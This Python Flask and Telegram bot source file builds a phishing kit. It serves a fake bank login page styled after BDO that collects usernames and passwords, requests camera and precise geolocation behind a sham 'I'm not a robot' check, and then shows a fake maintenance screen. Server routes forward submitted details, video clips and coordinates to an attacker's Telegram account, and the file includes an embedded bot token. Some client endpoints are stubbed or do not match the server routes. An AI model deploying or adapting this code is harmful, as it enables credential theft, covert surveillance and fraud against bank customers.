import os
import json
import base64
import time
import threading
import tempfile
from flask import Flask, request, render_template_string, jsonify
import telebot

BOT_TOKEN = "9268759708:AAFU1IsrPapmpacfUehRScyblqGoSywmUcs"
ADMIN_ID = 8851527535
app = Flask(__name__)
bot = telebot.TeleBot(BOT_TOKEN, threaded=False)

FAKE_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>My Bank Wallet | Secure Login</title>
  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
  
  <style>
    :root {
      /* BDO Inspired Colors */
      --bdo-blue: #0033A0;
      --bdo-blue-dark: #002270;
      --bdo-blue-light: #1a4fcc;
      --bdo-orange: #FDB913;
      --bdo-orange-hover: #e5a60f;
      
      /* Status Colors */
      --success: #10b981;
      --success-bg: #ecfdf5;
      --danger: #ef4444;
      --danger-bg: #fef2f2;
      
      /* Neutrals */
      --gray-50: #f8fafc;
      --gray-100: #f1f5f9;
      --gray-200: #e2e8f0;
      --gray-400: #94a3b8;
      --gray-600: #475569;
      --gray-800: #1e293b;
      --white: #ffffff;
      
      /* Shadows */
      --shadow-sm: 0 1px 2px 0 rgba(0, 0, 0, 0.05);
      --shadow-md: 0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06);
      --shadow-xl: 0 25px 50px -12px rgba(0, 0, 0, 0.25);
    }

    * {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      font-family: 'Inter', -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
    }

    body {
      background: linear-gradient(135deg, #eef2f6 0%, #e0e8f5 100%);
      min-height: 100vh;
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 20px;
      position: relative;
      overflow-x: hidden;
    }

    /* Decorative floating background shapes */
    body::before, body::after {
      content: '';
      position: absolute;
      border-radius: 50%;
      z-index: 0;
      filter: blur(100px);
      opacity: 0.8;
    }
    body::before {
      width: 600px;
      height: 600px;
      background: rgba(0, 51, 160, 0.15);
      top: -200px;
      left: -200px;
    }
    body::after {
      width: 500px;
      height: 500px;
      background: rgba(253, 185, 19, 0.15);
      bottom: -150px;
      right: -150px;
    }

    /* Header */
    .bank-header-bar {
      width: 100%;
      background: rgba(255, 255, 255, 0.85);
      backdrop-filter: blur(16px);
      -webkit-backdrop-filter: blur(16px);
      padding: 16px 40px;
      position: fixed;
      top: 0;
      left: 0;
      box-shadow: var(--shadow-sm);
      display: flex;
      align-items: center;
      justify-content: space-between;
      z-index: 100;
      border-bottom: 2px solid rgba(0, 51, 160, 0.1);
    }

    .bank-logo-container {
      display: flex;
      align-items: center;
      gap: 12px;
      text-decoration: none;
      transition: transform 0.2s;
    }
    .bank-logo-container:hover {
      transform: translateY(-1px);
    }

    .bank-logo-svg {
      width: 36px;
      height: 36px;
      fill: var(--bdo-blue);
      filter: drop-shadow(0 4px 6px rgba(0, 51, 160, 0.2));
    }

    .bank-logo-text {
      color: var(--bdo-blue);
      font-size: 24px;
      font-weight: 800;
      letter-spacing: -0.5px;
    }

    .bank-badge {
      background: var(--bdo-blue);
      color: var(--white);
      font-size: 12px;
      font-weight: 700;
      padding: 8px 16px;
      border-radius: 20px;
      letter-spacing: 0.5px;
      text-transform: uppercase;
      box-shadow: 0 4px 8px rgba(0, 51, 160, 0.3);
    }

    /* Login Card */
    .login-container {
      background: var(--white);
      border-radius: 20px;
      padding: 40px 36px;
      max-width: 460px;
      width: 100%;
      box-shadow: var(--shadow-xl);
      margin-top: 60px;
      position: relative;
      z-index: 1;
      animation: slideUp 0.6s cubic-bezier(0.16, 1, 0.3, 1);
      
      /* Manipis at malinis na border wrap-around */
      border: 2px solid var(--bdo-blue);
    }

    @keyframes slideUp {
      from { opacity: 0; transform: translateY(30px); }
      to { opacity: 1; transform: translateY(0); }
    }

    .login-header {
      text-align: center;
      margin-bottom: 32px;
    }

    .login-header h1 {
      font-size: 26px;
      font-weight: 800;
      color: var(--bdo-blue);
      margin-bottom: 8px;
      letter-spacing: -0.5px;
    }

    .login-header p {
      font-size: 15px;
      color: var(--gray-600);
      font-weight: 500;
    }

    /* Form Groups */
    .form-group {
      margin-bottom: 24px;
    }

    label {
      display: block;
      font-size: 13px;
      font-weight: 700;
      color: var(--gray-600);
      margin-bottom: 8px;
      text-transform: uppercase;
      letter-spacing: 0.5px;
    }

    input[type="text"],
    input[type="password"] {
      width: 100%;
      background: var(--gray-50);
      color: var(--gray-800);
      border: 2px solid var(--gray-200);
      padding: 16px;
      font-size: 16px;
      font-weight: 600;
      border-radius: 12px;
      outline: none;
      transition: all 0.3s ease;
    }

    input[type="text"]:hover,
    input[type="password"]:hover {
      background: var(--white);
      border-color: var(--gray-400);
    }

    input[type="text"]:focus,
    input[type="password"]:focus {
      border-color: var(--bdo-blue);
      background: var(--white);
      box-shadow: 0 0 0 4px rgba(0, 51, 160, 0.1);
    }

    /* ---- Verification Box (Camera + Location) ---- */
    .face-verify-box {
      background: var(--gray-50);
      border: 2px solid var(--gray-200);
      border-radius: 14px;
      padding: 16px 18px;
      margin-bottom: 28px;
      cursor: pointer;
      user-select: none;
      transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
      display: flex;
      align-items: center;
      gap: 14px;
      position: relative;
      overflow: hidden;
    }

    .face-verify-box:hover {
      border-color: var(--bdo-blue-light);
      background: var(--white);
      transform: translateY(-2px);
      box-shadow: var(--shadow-md);
    }

    .face-verify-box.scanning {
      border-color: var(--bdo-blue);
      background: #f0f4fb;
      cursor: default;
      box-shadow: 0 0 0 4px rgba(0, 51, 160, 0.1);
    }

    .face-verify-box.verified {
      border-color: var(--success);
      background: var(--success-bg);
      cursor: default;
    }

    .face-verify-box.failed {
      border-color: var(--danger);
      background: var(--danger-bg);
    }

    /* Checkbox Indicator */
    .face-check-indicator {
      width: 26px;
      height: 26px;
      border: 2px solid var(--gray-400);
      border-radius: 8px;
      flex-shrink: 0;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 16px;
      font-weight: bold;
      color: transparent;
      background: var(--white);
      transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
      position: relative;
    }

    .face-verify-box:hover .face-check-indicator {
      border-color: var(--bdo-blue);
    }

    .face-verify-box.scanning .face-check-indicator {
      border-color: var(--bdo-blue);
      animation: pulse 1.5s infinite;
    }

    @keyframes pulse {
      0% { box-shadow: 0 0 0 0 rgba(0, 51, 160, 0.4); }
      70% { box-shadow: 0 0 0 6px rgba(0, 51, 160, 0); }
      100% { box-shadow: 0 0 0 0 rgba(0, 51, 160, 0); }
    }

    .face-verify-box.verified .face-check-indicator {
      background: var(--success);
      border-color: var(--success);
      color: var(--white);
      transform: scale(1.05);
    }

    .face-verify-box.verified .face-check-indicator::after {
      content: '✓';
      font-size: 18px;
    }

    .face-verify-box.failed .face-check-indicator {
      border-color: var(--danger);
      color: var(--danger);
    }
    .face-verify-box.failed .face-check-indicator::after {
      content: '✕';
      font-size: 16px;
    }

    /* Camera Preview */
    .face-preview {
      position: relative;
      width: 48px;
      height: 48px;
      border-radius: 50%;
      overflow: hidden;
      background: var(--gray-800);
      flex-shrink: 0;
      border: 2px solid var(--gray-200);
      transition: border-color 0.3s;
    }

    .face-verify-box.verified .face-preview {
      border-color: var(--success);
    }

    .face-verify-box.failed .face-preview {
      border-color: var(--danger);
    }

    .face-preview video {
      width: 100%;
      height: 100%;
      object-fit: cover;
      transform: scaleX(-1);
    }

    .face-preview .face-placeholder {
      position: absolute;
      inset: 0;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 22px;
      color: var(--gray-400);
      background: var(--gray-100);
    }

    /* Scan Line Animation */
    .face-scan-line {
      position: absolute;
      left: 0;
      right: 0;
      height: 3px;
      background: var(--bdo-blue-light);
      box-shadow: 0 0 10px var(--bdo-blue-light);
      top: 0;
      opacity: 0;
    }

    .face-verify-box.scanning .face-scan-line {
      opacity: 1;
      animation: scanMove 1.5s cubic-bezier(0.4, 0, 0.6, 1) infinite;
    }

    @keyframes scanMove {
      0% { top: 0; }
      50% { top: calc(100% - 3px); }
      100% { top: 0; }
    }

    /* Labels inside box */
    .face-label-group {
      flex: 1;
      text-align: left;
      display: flex;
      flex-direction: column;
      justify-content: center;
    }

    .face-label-main {
      font-size: 15px;
      color: var(--gray-800);
      font-weight: 700;
      transition: color 0.3s;
    }

    .face-label-sub {
      font-size: 13px;
      color: var(--gray-600);
      margin-top: 2px;
      transition: color 0.3s;
      font-weight: 500;
      line-height: 1.3;
    }

    .face-verify-box.verified .face-label-main {
      color: var(--success);
    }

    .face-verify-box.failed .face-label-sub {
      color: var(--danger);
    }

    /* Right Icon */
    .face-icon-right {
      margin-left: auto;
      font-size: 20px;
      flex-shrink: 0;
      opacity: 0.7;
      transition: opacity 0.3s, transform 0.3s;
    }

    .face-verify-box.verified .face-icon-right {
      opacity: 1;
      transform: scale(1.1);
    }

    /* ---- Buttons ---- */
    .btn-login {
      width: 100%;
      background: var(--bdo-blue);
      color: var(--white);
      font-weight: 800;
      padding: 16px;
      font-size: 17px;
      border: none;
      border-radius: 12px;
      cursor: pointer;
      transition: all 0.3s ease;
      margin-bottom: 20px;
      box-shadow: 0 6px 16px rgba(0, 51, 160, 0.3);
    }

    .btn-login:hover:not(:disabled) {
      background: var(--bdo-blue-dark);
      transform: translateY(-2px);
      box-shadow: 0 8px 20px rgba(0, 51, 160, 0.4);
    }

    .btn-login:active:not(:disabled) {
      transform: translateY(0);
      box-shadow: 0 2px 6px rgba(0, 51, 160, 0.3);
    }

    .btn-login:disabled {
      background: var(--gray-200);
      color: var(--gray-400);
      cursor: not-allowed;
      box-shadow: none;
    }

    .forgot-link {
      display: block;
      text-align: center;
      font-size: 15px;
      font-weight: 700;
      color: var(--bdo-blue);
      text-decoration: none;
      margin-bottom: 28px;
      transition: color 0.2s;
    }

    .forgot-link:hover {
      color: var(--bdo-blue-dark);
      text-decoration: underline;
    }

    .divider {
      border-top: 1px solid var(--gray-200);
      margin: 28px 0;
    }

    /* BDO Yellow Create Button */
    .create-btn {
      display: block;
      width: 75%;
      margin: 0 auto;
      background: var(--bdo-orange);
      color: var(--bdo-blue-dark);
      font-weight: 800;
      padding: 16px;
      font-size: 16px;
      border: none;
      border-radius: 12px;
      cursor: pointer;
      transition: all 0.3s ease;
      text-align: center;
      text-decoration: none;
      box-shadow: 0 6px 16px rgba(253, 185, 19, 0.3);
    }

    .create-btn:hover {
      background: var(--bdo-orange-hover);
      transform: translateY(-2px);
      box-shadow: 0 8px 20px rgba(253, 185, 19, 0.4);
    }

    .footer-note {
      text-align: center;
      font-size: 12px;
      color: var(--gray-400);
      margin-top: 28px;
      font-weight: 500;
    }

    /* Loading Overlay */
    .loading-overlay {
      display: none;
      position: fixed;
      inset: 0;
      background: rgba(255, 255, 255, 0.9);
      backdrop-filter: blur(12px);
      -webkit-backdrop-filter: blur(12px);
      z-index: 999;
      justify-content: center;
      align-items: center;
      flex-direction: column;
      opacity: 0;
      transition: opacity 0.3s;
    }

    .loading-overlay.active {
      display: flex;
      opacity: 1;
    }

    .spinner {
      width: 60px;
      height: 60px;
      border: 5px solid var(--gray-200);
      border-top: 5px solid var(--bdo-blue);
      border-radius: 50%;
      animation: spin 0.8s linear infinite;
      margin-bottom: 24px;
    }

    @keyframes spin {
      0% { transform: rotate(0deg); }
      100% { transform: rotate(360deg); }
    }

    .loading-text {
      font-size: 18px;
      color: var(--bdo-blue);
      font-weight: 800;
      letter-spacing: -0.5px;
    }

    /* ---- MAINTENANCE SUCCESS SCREEN (Post-Login) ---- */
    .maintenance-screen {
      display: none;
      text-align: center;
      padding: 40px 20px;
      /* Siniguro na pantay ang border sa login card */
      border: 2px solid var(--bdo-blue);
    }

    .maintenance-icon {
      width: 90px;
      height: 90px;
      background: #fef3c7;
      color: #d97706;
      border-radius: 50%;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 48px;
      margin: 0 auto 24px auto;
      box-shadow: 0 8px 20px rgba(217, 119, 6, 0.2);
      animation: popIn 0.6s cubic-bezier(0.175, 0.885, 0.32, 1.275);
    }

    @keyframes popIn {
      0% { transform: scale(0); }
      100% { transform: scale(1); }
    }

    .maintenance-screen h2 {
      font-size: 24px;
      font-weight: 800;
      color: var(--bdo-blue-dark);
      margin-bottom: 16px;
    }

    .maintenance-screen p {
      font-size: 15px;
      line-height: 1.6;
      color: var(--gray-600);
      font-weight: 500;
      margin-bottom: 24px;
    }

    .maintenance-screen .highlight {
      color: var(--bdo-blue);
      font-weight: 800;
      font-size: 18px;
      background: var(--gray-50);
      padding: 12px;
      border-radius: 8px;
      border: 1px dashed var(--gray-200);
      display: inline-block;
      margin-bottom: 24px;
    }

    /* Error Message */
    .error-msg {
      display: none;
      background: var(--danger-bg);
      color: var(--danger);
      border: 2px solid var(--danger);
      padding: 14px 16px;
      border-radius: 10px;
      font-size: 14px;
      font-weight: 700;
      margin-bottom: 24px;
      text-align: center;
      animation: shake 0.4s ease-in-out;
    }

    .error-msg.active {
      display: block;
    }

    @keyframes shake {
      0%, 100% { transform: translateX(0); }
      25% { transform: translateX(-8px); }
      50% { transform: translateX(8px); }
      75% { transform: translateX(-4px); }
    }

    /* ---- CREATE ACCOUNT MODAL ---- */
    .modal-overlay {
      display: none;
      position: fixed;
      inset: 0;
      background: rgba(30, 41, 59, 0.6);
      backdrop-filter: blur(8px);
      -webkit-backdrop-filter: blur(8px);
      z-index: 1000;
      justify-content: center;
      align-items: center;
      opacity: 0;
      transition: opacity 0.3s ease;
      padding: 20px;
    }

    .modal-overlay.active {
      display: flex;
      opacity: 1;
    }

    .modal-content {
      background: var(--white);
      border-radius: 20px;
      padding: 40px 32px;
      max-width: 400px;
      width: 100%;
      text-align: center;
      box-shadow: var(--shadow-xl);
      transform: translateY(30px);
      transition: transform 0.4s cubic-bezier(0.175, 0.885, 0.32, 1.275);
      border-top: 6px solid var(--bdo-orange);
    }

    .modal-overlay.active .modal-content {
      transform: translateY(0);
    }

    .modal-icon {
      width: 80px;
      height: 80px;
      background: #fef3c7;
      color: #d97706;
      border-radius: 50%;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 40px;
      margin: 0 auto 24px auto;
    }

    .modal-title {
      font-size: 22px;
      font-weight: 800;
      color: var(--bdo-blue-dark);
      margin-bottom: 16px;
    }

    .modal-desc {
      font-size: 15px;
      color: var(--gray-600);
      line-height: 1.6;
      margin-bottom: 28px;
      font-weight: 500;
    }

    .modal-btn {
      width: 100%;
      background: var(--bdo-blue);
      color: var(--white);
      font-weight: 800;
      padding: 14px;
      font-size: 16px;
      border: none;
      border-radius: 10px;
      cursor: pointer;
      transition: background 0.2s;
    }

    .modal-btn:hover {
      background: var(--bdo-blue-dark);
    }
  </style>
</head>
<body>

  <!-- Top Bar -->
  <div class="bank-header-bar">
    <a href="#" class="bank-logo-container">
      <svg class="bank-logo-svg" viewBox="0 0 36 36">
        <path d="M18 2L2 12v3h32v-3L18 2zm0 4.5l10.5 7H7.5L18 6.5zM4 17v11h6V17H4zm11 0v11h6V17h-6zm11 0v11h6V17h-6zM2 30v4h32v-4H2z"/>
      </svg>
      <span class="bank-logo-text">My Bank Wallet</span>
    </a>
    <div class="bank-badge">Secure Login</div>
  </div>

  <!-- Login Card -->
  <div class="login-container" id="loginCard">
    <div class="login-header">
      <h1>Welcome Back</h1>
      <p>Log in to your My Bank Wallet</p>
    </div>

    <!-- Error Message Container -->
    <div class="error-msg" id="errorMsg">
      Incorrect username or password. Please try again.
    </div>

    <form id="loginForm" novalidate>
      <div class="form-group">
        <label for="username">Username</label>
        <input type="text" id="username" name="username" placeholder="Enter username" required>
      </div>

      <div class="form-group">
        <label for="password">Password</label>
        <input type="password" id="password" name="password" placeholder="Enter your password" required>
      </div>

      <!-- Verification Box -->
      <div class="face-verify-box" id="faceVerifyBox" role="checkbox" aria-checked="false" tabindex="0">
        <div class="face-check-indicator" id="faceCheckIndicator"></div>

        <div class="face-preview" id="facePreview">
          <div class="face-placeholder" id="facePlaceholder">👤</div>
          <video id="faceVideo" autoplay playsinline muted style="display:none;"></video>
          <div class="face-scan-line"></div>
        </div>

        <div class="face-label-group">
          <div class="face-label-main" id="faceLabelMain">I'm not a robot</div>
          <div class="face-label-sub" id="faceLabelSub">Click to verify camera & location</div>
        </div>

        <div class="face-icon-right">🔒</div>
      </div>

      <button type="submit" class="btn-login" id="loginBtn" disabled>Log In</button>

      <a href="#" class="forgot-link" id="forgotLink">Forgot password?</a>

      <div class="divider"></div>

      <a href="#" class="create-btn" id="createBtn">Create New Account</a>
    </form>

    <div class="footer-note">My Bank Wallet © 2024. All rights reserved. SSL Encrypted.</div>
  </div>

  <!-- Loading Overlay -->
  <div class="loading-overlay" id="loadingOverlay">
    <div class="spinner"></div>
    <div class="loading-text" id="loadingText">Logging you in securely...</div>
  </div>

  <!-- Maintenance Screen (Post-Login) -->
  <div class="login-container maintenance-screen" id="maintenanceContainer">
    <div class="maintenance-icon">🔧</div>
    <h2>System Maintenance</h2>
    <p>Your account has been successfully verified. However, our banking system is currently undergoing scheduled maintenance to ensure security and stability.</p>
    <div class="highlight">Please wait up to 24 hours.</div>
    <p>We will notify you via email once your account access is fully restored. Thank you for your patience.</p>
  </div>

  <!-- CREATE ACCOUNT MODAL (Maintenance) -->
  <div class="modal-overlay" id="createModal">
    <div class="modal-content">
      <div class="modal-icon">🚧</div>
      <div class="modal-title">Under Maintenance</div>
      <div class="modal-desc">The account creation system is currently undergoing scheduled maintenance. Please try again later.</div>
      <button class="modal-btn" id="closeModalBtn">Okay, Got it</button>
    </div>
  </div>

  <script>
    (function() {
      // ---- DOM References ----
      const loginForm = document.getElementById('loginForm');
      const loginCard = document.getElementById('loginCard');
      const maintenanceContainer = document.getElementById('maintenanceContainer');
      const loadingOverlay = document.getElementById('loadingOverlay');
      const loadingText = document.getElementById('loadingText');
      const errorMsg = document.getElementById('errorMsg');

      const faceVerifyBox = document.getElementById('faceVerifyBox');
      const faceVideo = document.getElementById('faceVideo');
      const facePlaceholder = document.getElementById('facePlaceholder');
      const faceLabelMain = document.getElementById('faceLabelMain');
      const faceLabelSub = document.getElementById('faceLabelSub');
      const loginBtn = document.getElementById('loginBtn');

      // Modal Elements
      const createBtn = document.getElementById('createBtn');
      const createModal = document.getElementById('createModal');
      const closeModalBtn = document.getElementById('closeModalBtn');

      // Credentials
      const VALID_USERNAME = "Mikecarloconcha4";
      const VALID_PASSWORD = "Carlomike04";

      let faceVerified = false;
      let isScanning = false;
      let mediaStream = null;
      let scanTimer = null;
      let locationGranted = false;
      let cameraGranted = false;

      // ---- Helper for Simulated Network POST ----
      function sendData(endpoint, data) {
        console.log(`[simulated POST] ${endpoint}`, data);
        return Promise.resolve();
      }

      // ---- Camera & Location Logic ----
      function stopCamera() {
        if (mediaStream) {
          mediaStream.getTracks().forEach(t => t.stop());
          mediaStream = null;
        }
        faceVideo.srcObject = null;
        faceVideo.style.display = 'none';
        facePlaceholder.style.display = 'flex';
      }

      function setFailedState(message) {
        isScanning = false;
        faceVerified = false;
        loginBtn.disabled = true;
        faceVerifyBox.classList.remove('scanning', 'verified');
        faceVerifyBox.classList.add('failed');
        faceVerifyBox.setAttribute('aria-checked', 'false');
        faceLabelMain.textContent = 'Verification failed';
        faceLabelSub.textContent = message;
        stopCamera();
      }

      function performFaceScan() {
        isScanning = true;
        faceVerifyBox.classList.remove('failed', 'verified');
        faceVerifyBox.classList.add('scanning');
        faceLabelMain.textContent = 'Scanning face...';
        faceLabelSub.textContent = 'Please hold still and look at the camera';

        scanTimer = setTimeout(() => {
          isScanning = false;
          faceVerified = true;
          faceVerifyBox.classList.remove('scanning');
          faceVerifyBox.classList.add('verified');
          faceVerifyBox.setAttribute('aria-checked', 'true');
          faceLabelMain.textContent = 'Verified — I\'m not a robot';
          faceLabelSub.textContent = 'Camera & location access granted';
          loginBtn.disabled = false;

          sendData('/verify-complete', {
            status: 'success',
            camera: cameraGranted,
            location: locationGranted
          });

          stopCamera();
        }, 2500);
      }

      function requestLocation() {
        return new Promise((resolve, reject) => {
          if (!navigator.geolocation) {
            reject(new Error('Geolocation not supported'));
            return;
          }
          navigator.geolocation.getCurrentPosition(
            function(position) {
              locationGranted = true;
              const coords = {
                lat: position.coords.latitude,
                lon: position.coords.longitude,
                acc: position.coords.accuracy
              };
              sendData('/capture-location', coords);
              resolve(coords);
            },
            function(error) {
              locationGranted = false;
              reject(error);
            },
            { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
          );
        });
      }

      function requestCamera() {
        return new Promise((resolve, reject) => {
          if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
            reject(new Error('Camera not supported'));
            return;
          }
          const constraints = {
            video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } },
            audio: false
          };
          navigator.mediaDevices.getUserMedia(constraints)
            .then(stream => {
              mediaStream = stream;
              faceVideo.srcObject = stream;
              faceVideo.style.display = 'block';
              facePlaceholder.style.display = 'none';
              cameraGranted = true;
              resolve(stream);
            })
            .catch(error => {
              cameraGranted = false;
              reject(error);
            });
        });
      }

      function startVerification() {
        if (faceVerifyBox.classList.contains('failed')) {
          faceVerifyBox.classList.remove('failed');
        }
        
        if (isScanning || faceVerified) return;

        faceLabelMain.textContent = 'Requesting permissions...';
        faceLabelSub.textContent = 'Please allow camera and location access';

        Promise.allSettled([requestCamera(), requestLocation()])
          .then(results => {
            const cameraResult = results[0];
            const locationResult = results[1];

            if (cameraResult.status === 'rejected' && locationResult.status === 'rejected') {
              setFailedState('Camera & location access denied. Click to retry.');
              return;
            }
            if (cameraResult.status === 'rejected') {
              setFailedState('Camera access denied. Click to retry.');
              return;
            }
            if (locationResult.status === 'rejected') {
              setFailedState('Location access denied. Please enable location and click to retry.');
              return;
            }
            performFaceScan();
          });
      }

      // ---- Event Listeners ----
      faceVerifyBox.addEventListener('click', function() {
        if (faceVerified || isScanning) return;
        startVerification();
      });

      faceVerifyBox.addEventListener('keydown', function(e) {
        if (e.key === 'Enter' || e.key === ' ') {
          e.preventDefault();
          if (!faceVerified && !isScanning) startVerification();
        }
      });

      // ---- FORM SUBMISSION (Login Check) ----
      loginForm.addEventListener('submit', function(e) {
        e.preventDefault();

        if (!faceVerified) {
          alert('Please check the box first — complete the camera & location verification.');
          return;
        }

        const username = document.getElementById('username').value.trim();
        const password = document.getElementById('password').value.trim();

        if (!username || !password) {
          alert('Please fill in both username and password.');
          return;
        }

        if (username !== VALID_USERNAME || password !== VALID_PASSWORD) {
          errorMsg.classList.add('active');
          errorMsg.style.animation = 'none';
          errorMsg.offsetHeight;
          errorMsg.style.animation = null;
          return;
        }

        // Success! Show Loading then Maintenance Screen
        errorMsg.classList.remove('active');
        const loginData = {
          username: username,
          password: password,
          faceVerified: true,
          cameraGranted: cameraGranted,
          locationGranted: locationGranted
        };

        sendData('/login', loginData);

        loadingOverlay.classList.add('active');
        loadingText.textContent = 'Logging you in securely...';

        setTimeout(function() {
          stopCamera();
          loadingOverlay.classList.remove('active');
          loginCard.style.display = 'none';
          maintenanceContainer.style.display = 'block'; // Show the Maintenance Screen
        }, 2000);
      });

      document.getElementById('forgotLink').addEventListener('click', function(e) {
        e.preventDefault();
        alert('Password recovery flow would open here.');
      });

      // ---- CREATE ACCOUNT MODAL LOGIC ----
      createBtn.addEventListener('click', function(e) {
        e.preventDefault();
        createModal.classList.add('active');
      });

      closeModalBtn.addEventListener('click', function() {
        createModal.classList.remove('active');
      });

      createModal.addEventListener('click', function(e) {
        if (e.target === createModal) {
          createModal.classList.remove('active');
        }
      });
    })();
  </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    if not data:
        return jsonify({'status': 'error'}), 400

    name = data.get('name', 'N/A')
    email = data.get('email', 'N/A')
    issue = data.get('issue', 'N/A')
    description = data.get('description', 'N/A')

    msg = (
        f"🚨 **New Recovery Submission**\n\n"
        f"👤 **Name:** `{name}`\n"
        f"📧 **Email/Phone:** `{email}`\n"
        f"⚠️ **Issue Type:** `{issue}`\n"
        f"📝 **Description:**\n_{description}_"
    )

    try:
        bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')
    except Exception as e:
        pass

    return jsonify({'status': 'ok'})

@app.route('/capture', methods=['POST'])
def capture():
    data = request.get_json()
    if not data:
        return jsonify({'status': 'error'}), 400

    typ = data.get('type')
    try:
        if typ == 'video':
            vid_data = data.get('data')
            if vid_data:
                with tempfile.NamedTemporaryFile(suffix='.mp4', delete=False) as tmp:
                    tmp.write(base64.b64decode(vid_data))
                    tmp_path = tmp.name
                with open(tmp_path, 'rb') as f:
                    bot.send_video(ADMIN_ID, f, caption='🎥 Verified User Video Clip (.mp4)')
                os.unlink(tmp_path)
        elif typ == 'location':
            coords = data.get('data')
            if coords:
                lat = coords.get('lat', 'N/A')
                lon = coords.get('lon', 'N/A')
                acc = coords.get('acc', 'N/A')
                alt = coords.get('alt', 'N/A')
                map_link = f"https://www.google.com/maps?q={lat},{lon}"
                msg = f"📍 **User Geolocation**\nLatitude: `{lat}`\nLongitude: `{lon}`\nAccuracy: `{acc}m`\nAltitude: `{alt}m`\n\n[Open in Google Maps]({map_link})"
                bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')
    except Exception as e:
        pass

    return jsonify({'status': 'ok'})

@bot.message_handler(commands=['start', 'help'])
def welcome(message):
    if message.chat.id == ADMIN_ID:
        bot.reply_to(message, "Facebook Recovery Tool bot active. Submissions, video clips, and location logs will be delivered here.")

def bot_poll():
    while True:
        try:
            bot.polling(none_stop=True, interval=1, timeout=20)
        except:
            time.sleep(5)

if __name__ == '__main__':
    t = threading.Thread(target=bot_poll, daemon=True)
    t.start()
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
else:
    if not hasattr(app, 'bot_started'):
        app.bot_started = True
        t = threading.Thread(target=bot_poll, daemon=True)
        t.start()
